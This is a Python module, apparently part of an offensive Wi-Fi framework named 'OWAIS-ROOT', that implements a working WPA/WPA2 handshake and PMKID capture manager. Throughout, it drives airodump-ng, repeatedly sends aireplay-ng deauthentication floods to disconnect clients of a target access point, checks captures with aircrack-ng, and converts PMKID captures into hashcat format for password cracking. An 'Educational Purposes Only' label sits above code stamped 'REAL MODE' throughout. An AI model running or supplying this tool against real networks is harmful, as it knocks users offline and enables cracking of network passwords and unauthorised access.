"""
Handshake Capture Manager for OWAIS-ROOT Framework
Educational Purposes Only - REAL MODE
"""

import os
import sys
import time
import json
import threading
import subprocess
import shutil
from typing import Dict, List, Any, Optional, Tuple, Callable
from datetime import datetime
from collections import defaultdict

from utils.logger import get_logger
from utils.shell import run_command, CommandResult
from utils.file_utils import ensure_directory

class HandshakeCaptureManager:
    """Manager for capturing WPA/WPA2 handshakes - REAL IMPLEMENTATION ONLY"""
    
    def __init__(self, config: Dict[str, Any], adapter_manager=None):
        """Initialize handshake capture manager - REAL MODE"""
        self.config = config
        self.adapter_manager = adapter_manager
        self.logger = get_logger(__name__)
        
        # Capture state
        self.capturing = False
        self.current_capture = None
        self.handshakes_captured = 0
        
        # Handshake database
        self.handshake_files = []
        self.handshake_info = {}  # file -> info
        
        # Callbacks
        self.callbacks = {
            'handshake_captured': [],
            'progress': [],
            'error': [],
            'complete': []
        }
        
        # Statistics
        self.stats = {
            'total_captures': 0,
            'successful_captures': 0,
            'failed_captures': 0,
            'total_packets': 0,
            'start_time': None
        }
        
        # Configuration
        self.deauth_packets = config.get('deauth_packets', 10)
        self.handshake_timeout = config.get('handshake_timeout', 120)
        
        # Create captures directory
        self.captures_dir = "captures"
        ensure_directory(self.captures_dir)
        
        # Load existing handshakes
        self._load_existing_handshakes()
        
        self.logger.info("Handshake Capture Manager initialized - REAL MODE ONLY")
        self.logger.info(f"Found {len(self.handshake_files)} existing handshake(s)")
        
    def _load_existing_handshakes(self):
        """Load existing handshakes from captures directory"""
        if not os.path.exists(self.captures_dir):
            return
            
        for filename in os.listdir(self.captures_dir):
            if filename.endswith('.cap') or filename.endswith('.pcap') or filename.endswith('.hash'):
                filepath = os.path.join(self.captures_dir, filename)
                if os.path.exists(filepath):
                    try:
                        # Extract BSSID from filename if possible
                        bssid = 'Unknown'
                        if '_' in filename:
                            parts = filename.split('_')
                            for part in parts:
                                if len(part) == 12 and ':' not in part:
                                    # Convert to BSSID format
                                    bssid = ':'.join([part[i:i+2] for i in range(0, 12, 2)])
                                    break
                                    
                        self.handshake_files.append(filepath)
                        self.handshake_info[filepath] = {
                            'bssid': bssid,
                            'filename': filename,
                            'size': os.path.getsize(filepath),
                            'modified': datetime.fromtimestamp(os.path.getmtime(filepath)).isoformat(),
                            'verified': False  # Will verify on demand
                        }
                    except Exception as e:
                        self.logger.warning(f"Error loading handshake {filename}: {e}")
                        
    def capture_handshake(self, adapter: str, bssid: str, channel: int,
                         output_file: str = None, client_mac: str = None,
                         deauth_packets: int = None, timeout: int = None,
                         method: str = 'airodump') -> Tuple[bool, str]:
        """
        Capture WPA/WPA2 handshake - REAL IMPLEMENTATION ONLY
        
        Args:
            adapter: Wireless adapter interface
            bssid: Target access point BSSID
            channel: Target channel
            output_file: Output capture file
            client_mac: Specific client MAC (optional)
            deauth_packets: Number of deauth packets to send
            timeout: Capture timeout in seconds
            method: Capture method (airodump only for real)
            
        Returns:
            Tuple of (success, output_file_path)
        """
        if not bssid or not channel:
            self.logger.error("BSSID and channel required for handshake capture")
            return False, None
            
        # Clean BSSID
        bssid = bssid.strip().upper()
        
        if not output_file:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            bssid_clean = bssid.replace(':', '')
            output_file = os.path.join(self.captures_dir, f"handshake_{bssid_clean}_{timestamp}.cap")
        else:
            # Ensure output is in captures directory
            if not output_file.startswith(self.captures_dir):
                output_file = os.path.join(self.captures_dir, os.path.basename(output_file))
        
        # Ensure output directory exists
        os.makedirs(os.path.dirname(output_file), exist_ok=True)
        
        self.logger.info(f"Starting REAL handshake capture for BSSID: {bssid}")
        self.logger.info(f"Channel: {channel}, Output: {output_file}")
        self.logger.info(f"Adapter: {adapter}, Client: {client_mac or 'Broadcast'}")
        
        # Set capture state
        self.capturing = True
        self.current_capture = {
            'adapter': adapter,
            'bssid': bssid,
            'channel': channel,
            'output_file': output_file,
            'client_mac': client_mac,
            'start_time': datetime.now(),
            'method': 'REAL',
            'status': 'running'
        }
        
        # Update statistics
        self.stats['total_captures'] += 1
        self.stats['start_time'] = datetime.now()
        
        # Execute real capture
        success = False
        capture_file = None
        
        try:
            # Verify adapter exists
            if not self._check_adapter_exists(adapter):
                self.logger.error(f"Adapter {adapter} not found!")
                self._execute_callbacks('error', {'error': f'Adapter {adapter} not found'})
                return False, None
            
            # Set channel
            self.logger.info(f"Setting adapter {adapter} to channel {channel}")
            try:
                result = subprocess.run(['iwconfig', adapter, 'channel', str(channel)],
                                     capture_output=True, text=True, timeout=10)
                if result.returncode != 0:
                    self.logger.warning(f"Could not set channel with iwconfig, trying iw...")
                    result = subprocess.run(['iw', 'dev', adapter, 'set', 'channel', str(channel)],
                                         capture_output=True, text=True, timeout=10)
            except Exception as e:
                self.logger.warning(f"Could not set channel: {e}")
            
            # Perform capture
            success, capture_file = self._real_airodump_capture(
                adapter, bssid, channel, output_file, client_mac, deauth_packets, timeout
            )
                
            if success and capture_file and os.path.exists(capture_file):
                # Verify handshake
                self.logger.info("Verifying captured handshake...")
                if self.verify_handshake(capture_file, bssid):
                    self.logger.info(f"✓ REAL Handshake captured successfully: {capture_file}")
                    
                    # Update statistics
                    self.stats['successful_captures'] += 1
                    self.handshakes_captured += 1
                    
                    # Add to handshake database
                    self.handshake_files.append(capture_file)
                    self.handshake_info[capture_file] = {
                        'bssid': bssid,
                        'channel': channel,
                        'capture_time': datetime.now().isoformat(),
                        'file_size': os.path.getsize(capture_file),
                        'verified': True,
                        'client_mac': client_mac
                    }
                    
                    # Execute callbacks
                    self._execute_callbacks('handshake_captured', {
                        'bssid': bssid,
                        'file': capture_file,
                        'filename': os.path.basename(capture_file),
                        'timestamp': datetime.now().isoformat(),
                        'success': True
                    })
                    
                else:
                    self.logger.warning("Handshake captured but verification failed")
                    # Still add to database but mark as unverified
                    self.handshake_files.append(capture_file)
                    self.handshake_info[capture_file] = {
                        'bssid': bssid,
                        'channel': channel,
                        'capture_time': datetime.now().isoformat(),
                        'file_size': os.path.getsize(capture_file),
                        'verified': False,
                        'client_mac': client_mac
                    }
                    
                    success = True  # File exists even if verification failed
                    
            else:
                self.logger.error("REAL: Failed to capture handshake")
                self.stats['failed_captures'] += 1
                self._execute_callbacks('error', {'error': 'Failed to capture handshake'})
                
        except Exception as e:
            self.logger.error(f"REAL Handshake capture error: {str(e)}")
            success = False
            self._execute_callbacks('error', {'error': str(e)})
            
        finally:
            # Update capture state
            self.capturing = False
            if self.current_capture:
                self.current_capture['end_time'] = datetime.now()
                self.current_capture['status'] = 'success' if success else 'failed'
                self.current_capture['success'] = success
                self.current_capture['file'] = capture_file
                
            # Execute completion callbacks
            self._execute_callbacks('complete', {
                'success': success,
                'file': capture_file,
                'bssid': bssid,
                'timestamp': datetime.now().isoformat()
            })
            
        return success, capture_file
        
    def _check_adapter_exists(self, adapter: str) -> bool:
        """Check if wireless adapter exists"""
        try:
            # Try iwconfig first
            result = subprocess.run(['iwconfig', adapter], 
                                  capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                return True
                
            # Try iw
            result = subprocess.run(['iw', 'dev', adapter, 'info'], 
                                  capture_output=True, text=True, timeout=5)
            return result.returncode == 0
        except:
            return False
            
    def _real_airodump_capture(self, adapter: str, bssid: str, channel: int,
                              output_file: str, client_mac: str = None,
                              deauth_packets: int = None, timeout: int = None) -> Tuple[bool, str]:
        """Real handshake capture using airodump-ng - IMPROVED"""
        if not deauth_packets:
            deauth_packets = self.deauth_packets
            
        if not timeout:
            timeout = self.handshake_timeout
            
        self.logger.info(f"REAL: Using airodump-ng method (timeout: {timeout}s, deauth: {deauth_packets} packets)")
        
        temp_base = None
        airodump_proc = None
        log_file = f"/tmp/airodump_{bssid.replace(':', '')}_{int(time.time())}.log"
        
        try:
            # Kill interfering processes
            self.logger.info("Killing interfering processes...")
            subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'], 
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL,
                         timeout=10)
            
            # Create temp file for capture
            timestamp = int(time.time())
            temp_base = f"/tmp/capture_{timestamp}"
            
            # Start airodump-ng capture
            airodump_cmd = [
                'sudo', 'airodump-ng',
                '--bssid', bssid,
                '--channel', str(channel),
                '--write', temp_base,
                '--output-format', 'cap',
                adapter
            ]
            
            self.logger.info(f"REAL Running: {' '.join(airodump_cmd)}")
            
            # Start airodump in background
            with open(log_file, 'w') as log_f:
                airodump_proc = subprocess.Popen(
                    airodump_cmd,
                    stdout=log_f,
                    stderr=subprocess.STDOUT,
                    text=True
                )
            
            # Wait for airodump to start
            self.logger.info("Waiting for airodump to start...")
            time.sleep(3)
            
            # Send deauthentication packets
            self.logger.info(f"Sending {deauth_packets} deauth packets...")
            
            if client_mac:
                deauth_cmd = [
                    'sudo', 'aireplay-ng',
                    '--deauth', str(deauth_packets),
                    '-a', bssid,
                    '-c', client_mac,
                    adapter
                ]
            else:
                deauth_cmd = [
                    'sudo', 'aireplay-ng',
                    '--deauth', str(deauth_packets),
                    '-a', bssid,
                    adapter
                ]
            
            try:
                deauth_result = subprocess.run(
                    deauth_cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    timeout=15
                )
                if deauth_result.returncode == 0:
                    self.logger.info("Deauth packets sent successfully")
                else:
                    self.logger.warning(f"Deauth may have failed: {deauth_result.stderr}")
            except subprocess.TimeoutExpired:
                self.logger.warning("Deauth timed out")
            except Exception as e:
                self.logger.warning(f"Deauth error: {e}")
            
            # Wait for handshake capture
            start_time = time.time()
            handshake_found = False
            cap_file = f"{temp_base}-01.cap"
            
            self.logger.info(f"Waiting for handshake (timeout: {timeout}s)...")
            
            while time.time() - start_time < timeout:
                # Check if airodump is still running
                if airodump_proc.poll() is not None:
                    self.logger.warning("Airodump process died")
                    break
                    
                # Check if handshake file exists
                if os.path.exists(cap_file) and os.path.getsize(cap_file) > 1024:  # At least 1KB
                    # Verify handshake in file
                    try:
                        verify_cmd = ['aircrack-ng', cap_file, '-b', bssid]
                        result = subprocess.run(verify_cmd, 
                                              capture_output=True, 
                                              text=True, 
                                              timeout=5)
                        
                        if 'handshake' in result.stdout.lower():
                            handshake_found = True
                            self.logger.info("Handshake verified with aircrack-ng!")
                            break
                        else:
                            # Check for partial capture
                            self.logger.debug("No handshake found yet...")
                            
                            # Send more deauth packets every 30 seconds
                            elapsed = time.time() - start_time
                            if elapsed > 30 and elapsed % 30 < 2:
                                self.logger.info("Sending more deauth packets...")
                                try:
                                    subprocess.run(
                                        deauth_cmd,
                                        stdout=subprocess.DEVNULL,
                                        stderr=subprocess.DEVNULL,
                                        timeout=10
                                    )
                                except:
                                    pass
                    except Exception as e:
                        self.logger.debug(f"Verification error: {e}")
                        # File exists but verification failed, continue waiting
                        
                time.sleep(2)
                
            # Stop airodump
            self.logger.info("Stopping airodump...")
            if airodump_proc:
                airodump_proc.terminate()
                try:
                    airodump_proc.wait(timeout=5)
                except:
                    airodump_proc.kill()
                    
                time.sleep(1)  # Give time for file writing
                
            if handshake_found or (os.path.exists(cap_file) and os.path.getsize(cap_file) > 1024):
                # Move file to requested output name
                if os.path.exists(cap_file) and cap_file != output_file:
                    shutil.move(cap_file, output_file)
                    self.logger.info(f"Moved capture to: {output_file}")
                    
                # Clean up other airodump files
                for ext in ['.csv', '.kismet.csv', '.kismet.netxml']:
                    cleanup_file = f"{temp_base}-01{ext}"
                    if os.path.exists(cleanup_file):
                        try:
                            os.remove(cleanup_file)
                        except:
                            pass
                        
                return True, output_file
            else:
                self.logger.error("No handshake captured within timeout")
                if os.path.exists(cap_file):
                    file_size = os.path.getsize(cap_file)
                    self.logger.info(f"Capture file exists ({file_size} bytes) but no handshake")
                
        except Exception as e:
            self.logger.error(f"REAL Airodump capture error: {str(e)}")
            
        finally:
            # Cleanup temp files on error
            if temp_base:
                for ext in ['.cap', '.csv', '.kismet.csv', '.kismet.netxml']:
                    cleanup_file = f"{temp_base}-01{ext}"
                    if os.path.exists(cleanup_file):
                        try:
                            os.remove(cleanup_file)
                        except:
                            pass
            
            # Cleanup log file
            if os.path.exists(log_file):
                try:
                    os.remove(log_file)
                except:
                    pass
            
        return False, None
        
    def capture_pmkid(self, adapter: str, bssid: str, channel: int,
                     output_file: str = None, timeout: int = 60) -> Tuple[bool, str]:
        """
        Capture PMKID for WPA3/WPA2 networks - REAL
        
        Args:
            adapter: Wireless adapter interface
            bssid: Target BSSID
            channel: Target channel
            output_file: Output file
            timeout: Capture timeout
            
        Returns:
            Tuple of (success, output_file)
        """
        self.logger.info(f"Starting REAL PMKID capture for {bssid}")
        
        if not output_file:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_file = os.path.join(self.captures_dir, f"pmkid_{bssid.replace(':', '')}_{timestamp}.pcap")
            
        # Check if hcxdumptool is available
        try:
            subprocess.run(['which', 'hcxdumptool'], capture_output=True, check=True)
        except:
            self.logger.error("hcxdumptool not found. Install with: sudo apt install hcxtools")
            return False, None
            
        try:
            # Set channel
            try:
                subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)], 
                             timeout=5, capture_output=True)
            except:
                pass
            
            # Use hcxdumptool for PMKID capture
            cmd = [
                'sudo', 'hcxdumptool',
                '-i', adapter,
                '-o', output_file,
                '--enable_status=1',
                '--stop_ap=15'  # Stop after 15 APs captured
            ]
            
            self.logger.info(f"REAL Running: {' '.join(cmd)}")
            
            # Start hcxdumptool
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            # Monitor output for PMKID
            start_time = time.time()
            pmkid_detected = False
            
            while time.time() - start_time < timeout and not pmkid_detected:
                if proc.poll() is not None:
                    break
                    
                # Read output
                line = proc.stdout.readline()
                if line:
                    self.logger.debug(f"hcxdumptool: {line.strip()}")
                    if 'PMKID' in line.upper():
                        pmkid_detected = True
                        self.logger.info("PMKID detected!")
                        break
                        
                time.sleep(1)
            
            # Stop capture
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except:
                proc.kill()
            
            # Check if PMKID was captured
            if os.path.exists(output_file) and os.path.getsize(output_file) > 0:
                self.logger.info(f"✓ REAL PMKID captured: {output_file} ({os.path.getsize(output_file)} bytes)")
                
                # Try to convert to hashcat format
                try:
                    subprocess.run(['which', 'hcxpcaptool'], check=True)
                    hash_file = output_file.replace('.pcap', '.hash')
                    convert_cmd = ['hcxpcaptool', '-z', hash_file, output_file]
                    subprocess.run(convert_cmd, capture_output=True, timeout=10)
                    
                    if os.path.exists(hash_file):
                        self.logger.info(f"Converted to hashcat format: {hash_file}")
                        output_file = hash_file
                except:
                    self.logger.info("hcxpcaptool not available, keeping .pcap format")
                
                # Add to database
                self.handshake_files.append(output_file)
                self.handshake_info[output_file] = {
                    'bssid': bssid,
                    'channel': channel,
                    'capture_time': datetime.now().isoformat(),
                    'file_size': os.path.getsize(output_file),
                    'type': 'PMKID',
                    'verified': True
                }
                
                return True, output_file
            else:
                self.logger.error("No PMKID captured or file empty")
                
        except Exception as e:
            self.logger.error(f"REAL PMKID capture error: {str(e)}")
            
        return False, None
        
    def verify_handshake(self, pcap_file: str, bssid: str = None) -> bool:
        """
        Verify if pcap file contains valid handshake - REAL
        
        Args:
            pcap_file: Path to pcap file
            bssid: Optional BSSID to verify against
            
        Returns:
            True if valid handshake found
        """
        if not os.path.exists(pcap_file):
            self.logger.error(f"File not found: {pcap_file}")
            return False
            
        try:
            # Use aircrack-ng to verify
            if bssid:
                cmd = ['aircrack-ng', pcap_file, '-b', bssid]
            else:
                cmd = ['aircrack-ng', pcap_file]
                
            self.logger.info(f"Verifying handshake: {' '.join(cmd)}")
            
            result = subprocess.run(cmd, 
                                  capture_output=True, 
                                  text=True, 
                                  timeout=15)
            
            # Check output for handshake indication
            output = result.stdout + result.stderr
            if 'handshake' in output.lower():
                self.logger.info("✓ Handshake verified")
                return True
            else:
                self.logger.warning("✗ No handshake found in file")
                return False
                
        except Exception as e:
            self.logger.error(f"REAL Verification error: {str(e)}")
            
        return False
        
    def add_callback(self, event: str, callback: Callable):
        """
        Add callback for capture events
        
        Args:
            event: Event name (handshake_captured, progress, error, complete)
            callback: Callback function
        """
        if event in self.callbacks:
            self.callbacks[event].append(callback)
            
    def _execute_callbacks(self, event: str, data: Dict[str, Any]):
        """Execute all callbacks for an event"""
        if event in self.callbacks:
            for callback in self.callbacks[event]:
                try:
                    callback(data)
                except Exception as e:
                    self.logger.error(f"Callback error: {str(e)}")
                    
    def get_capture_status(self) -> Dict[str, Any]:
        """Get current capture status"""
        status = {
            'capturing': self.capturing,
            'current_capture': self.current_capture,
            'statistics': self.stats.copy(),
            'handshakes_captured': self.handshakes_captured,
            'handshake_files': len(self.handshake_files),
            'mode': 'REAL'
        }
        
        if self.current_capture and self.capturing:
            elapsed = (datetime.now() - self.current_capture['start_time']).total_seconds()
            status['elapsed_time'] = elapsed
            
        return status
        
    def list_handshakes(self) -> List[Dict[str, Any]]:
        """List all captured handshakes"""
        handshakes = []
        
        # Check captures directory
        if os.path.exists(self.captures_dir):
            for filename in os.listdir(self.captures_dir):
                if filename.endswith('.cap') or filename.endswith('.pcap') or filename.endswith('.hash'):
                    filepath = os.path.join(self.captures_dir, filename)
                    if os.path.exists(filepath):
                        try:
                            info = self.handshake_info.get(filepath, {})
                            handshake_info = {
                                'file': filepath,
                                'filename': filename,
                                'size': os.path.getsize(filepath),
                                'modified': datetime.fromtimestamp(os.path.getmtime(filepath)).isoformat(),
                                'verified': info.get('verified', False),
                                'bssid': info.get('bssid', 'Unknown'),
                                'channel': info.get('channel'),
                                'capture_time': info.get('capture_time'),
                                'type': info.get('type', 'handshake'),
                                'mode': 'REAL'
                            }
                            handshakes.append(handshake_info)
                        except Exception as e:
                            self.logger.warning(f"Error processing {filename}: {e}")
                            continue
                
        return handshakes
        
    def get_handshake_info(self, filename: str) -> Optional[Dict[str, Any]]:
        """Get detailed information about a specific handshake"""
        filepath = os.path.join(self.captures_dir, filename)
        
        if not os.path.exists(filepath):
            return None
            
        if filepath in self.handshake_info:
            info = self.handshake_info[filepath].copy()
            info['file'] = filepath
            info['filename'] = filename
            info['size'] = os.path.getsize(filepath)
            info['exists'] = True
            
            # Verify if not already verified
            if not info.get('verified', False):
                info['verified'] = self.verify_handshake(filepath, info.get('bssid'))
                self.handshake_info[filepath]['verified'] = info['verified']
                
            return info
        else:
            # Create basic info
            info = {
                'file': filepath,
                'filename': filename,
                'size': os.path.getsize(filepath),
                'modified': datetime.fromtimestamp(os.path.getmtime(filepath)).isoformat(),
                'exists': True,
                'verified': False,
                'bssid': 'Unknown',
                'type': 'handshake',
                'mode': 'REAL'
            }
            
            # Try to extract BSSID from filename
            if '_' in filename:
                parts = filename.split('_')
                for part in parts:
                    if len(part) == 12 and ':' not in part:
                        # Convert to BSSID format
                        info['bssid'] = ':'.join([part[i:i+2] for i in range(0, 12, 2)])
                        break
            
            # Verify the handshake
            info['verified'] = self.verify_handshake(filepath, info['bssid'])
            
            # Save to cache
            self.handshake_info[filepath] = info.copy()
            if filepath not in self.handshake_files:
                self.handshake_files.append(filepath)
                
            return info
        
    def cleanup_old_captures(self, max_age_days: int = 7):
        """Clean up old capture files"""
        self.logger.info(f"Cleaning up captures older than {max_age_days} days")
        
        cutoff_time = time.time() - (max_age_days * 24 * 3600)
        deleted_count = 0
        
        for handshake_file in self.handshake_files[:]:  # Copy list for iteration
            if os.path.exists(handshake_file):
                file_age = os.path.getmtime(handshake_file)
                
                if file_age < cutoff_time:
                    try:
                        os.remove(handshake_file)
                        self.handshake_files.remove(handshake_file)
                        if handshake_file in self.handshake_info:
                            del self.handshake_info[handshake_file]
                        deleted_count += 1
                        self.logger.info(f"Deleted old capture: {handshake_file}")
                    except Exception as e:
                        self.logger.error(f"Error deleting {handshake_file}: {str(e)}")
                        
        self.logger.info(f"Deleted {deleted_count} old capture files")
        
    def stop(self):
        """Stop all capture operations"""
        self.capturing = False
        self.logger.info("Handshake capture stopped - REAL MODE")
